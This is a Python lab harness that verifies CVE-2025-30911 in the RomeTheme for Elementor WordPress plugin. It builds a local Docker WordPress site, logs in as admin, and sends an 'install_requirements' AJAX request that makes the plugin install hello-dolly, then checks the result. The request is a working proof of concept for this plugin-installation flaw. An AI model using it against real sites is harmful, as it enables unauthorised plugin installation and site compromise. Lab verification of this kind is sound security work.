#!/usr/bin/env python3
"""CVE-2025-30911 — verifikasi dengan Elementor terpasang sebagai dependency."""
import os, re, sys, json, time, shutil, urllib.request, urllib.parse, http.cookiejar, subprocess
sys.path.insert(0, "/home/fayrieren/0xfay-lab-verified/work/labs")
from verify_cve import ACTIVE, SUDO_ENV

CVE, SLUG = "CVE-2025-30911", "rometheme-for-elementor"
PORT = 8095
base = f"http://127.0.0.1:{PORT}"

# compose with two plugin mounts
COMPOSE = '''services:
  db:
    image: mariadb:11
    environment: {MARIADB_ROOT_PASSWORD: rootpw, MARIADB_DATABASE: wordpress}
    volumes: [db:/var/lib/mysql]
  wp:
    image: wordpress:6.7-php8.2-apache
    depends_on: [db]
    ports: ["%PORT%:80"]
    environment:
      WORDPRESS_CONFIG_EXTRA: |
        ini_set('display_errors', 0);
        define('WP_DEBUG_DISPLAY', false);
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: root
      WORDPRESS_DB_PASSWORD: rootpw
      WORDPRESS_DB_NAME: wordpress
    volumes:
      - ./plugin:/var/www/html/wp-content/plugins/%SLUG%
      - ./elementor:/var/www/html/wp-content/plugins/elementor
  cli:
    image: wordpress:cli-php8.2
    depends_on: [wp]
    user: "33:33"
    environment: {WORDPRESS_DB_HOST: db, WORDPRESS_DB_USER: root, WORDPRESS_DB_PASSWORD: rootpw, WORDPRESS_DB_NAME: wordpress}
    volumes:
      - ./plugin:/var/www/html/wp-content/plugins/%SLUG%
      - ./elementor:/var/www/html/wp-content/plugins/elementor
    entrypoint: ["sleep","infinity"]
volumes:
  db: {}
'''

def sudo(*a, cwd=ACTIVE, timeout=180):
    try: return subprocess.run(["sudo","-A",*a],env=SUDO_ENV,cwd=cwd,capture_output=True,text=True,timeout=timeout)
    except subprocess.TimeoutExpired: return None

def up():
    shutil.rmtree(ACTIVE, ignore_errors=True); os.makedirs(ACTIVE)
    d = f"/home/fayrieren/0xfay-lab-verified/work/labs/plugins/{CVE}"
    subs = [os.path.join(d, x) for x in os.listdir(d) if os.path.isdir(os.path.join(d, x))]
    shutil.copytree(subs[0], os.path.join(ACTIVE, "plugin"))
    el = "/home/fayrieren/0xfay-lab-verified/work/labs/deps/elementor/elementor"
    shutil.copytree(el, os.path.join(ACTIVE, "elementor"))
    open(os.path.join(ACTIVE, "docker-compose.yml"), "w").write(COMPOSE.replace("%PORT%", str(PORT)).replace("%SLUG%", SLUG).replace("db: {}", "db: {}"))
    r = sudo("docker", "compose", "up", "-d", timeout=300)
    return r is not None and r.returncode == 0, (r.stderr[-200:] if r else "timeout")

def down():
    sudo("docker", "compose", "down", "-v", timeout=90)

def seed():
    php = """<?php
$_SERVER['HTTP_HOST'] = '127.0.0.1:8095';
require '/var/www/html/wp-load.php';
require_once ABSPATH . 'wp-admin/includes/plugin.php';
if (get_user_by('login','admin') === null) {
    wp_install('Lab','admin','admin@lab.local',true,'','adminpass');
}
foreach (['elementor/elementor.php','{SLUG}/RomeTheme.php'] as $p) {
    $r = activate_plugin($p);
    echo "ACT $p: " . (is_wp_error($r) ? $r->get_error_message() : 'OK') . "\\n";
}
echo "EL_LOADED:" . did_action('elementor/loaded') . "\\n";
""".replace("{SLUG}", SLUG)
    r = subprocess.run(["sudo","-A","docker","compose","exec","-T","wp","sh","-c","cat > /tmp/s.php && cd /var/www/html && php /tmp/s.php 2>&1"],
                       env=SUDO_ENV, cwd=ACTIVE, input=php, capture_output=True, text=True, timeout=180)
    return (r.stdout[-400:] + "|ERR:" + r.stderr[-300:] + "|rc=" + str(r.returncode))

ok, err = up()
if not ok: print("COMPOSE_FAIL", err); down(); sys.exit(1)
time.sleep(16)
print("seed:", seed())
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj)); op.addheaders = [("User-Agent","Mozilla/5.0")]
op.open(base + "/wp-login.php", data=urllib.parse.urlencode({"log":"admin","pwd":"adminpass","wp-submit":"Log In","redirect_to":f"{base}/wp-admin/","testcookie":"1"}).encode())
cookies = "; ".join(f"{c.name}={c.value}" for c in cj)
req = urllib.request.Request(base + "/wp-admin/admin-ajax.php",
                             data=urllib.parse.urlencode({"action":"install_requirements","plugin":"hello-dolly/hello.php"}).encode(),
                             method="POST")
req.add_header("Cookie", cookies); req.add_header("Referer", base + "/wp-admin/")
try:
    r = op.open(req, timeout=180); print("AJAX:", r.status, r.read().decode("utf-8","replace")[:250])
except urllib.error.HTTPError as e: print("AJAX HTTP", e.code, e.read()[:200])

# objective proof
php = """<?php require '/var/www/html/wp-load.php'; echo "ACTIVE:" . json_encode(get_option('active_plugins')) . " EXISTS:" . (file_exists(WP_PLUGIN_DIR.'/hello-dolly/hello.php')?'1':'0');"""
rr = subprocess.run(["sudo","-A","docker","compose","exec","-T","wp","sh","-c","cat > /tmp/chk.php && cd /var/www/html && php /tmp/chk.php"],
                    env=SUDO_ENV, cwd=ACTIVE, input=php, capture_output=True, text=True, timeout=90)
print("PROOF:", rr.stdout[:400])
down()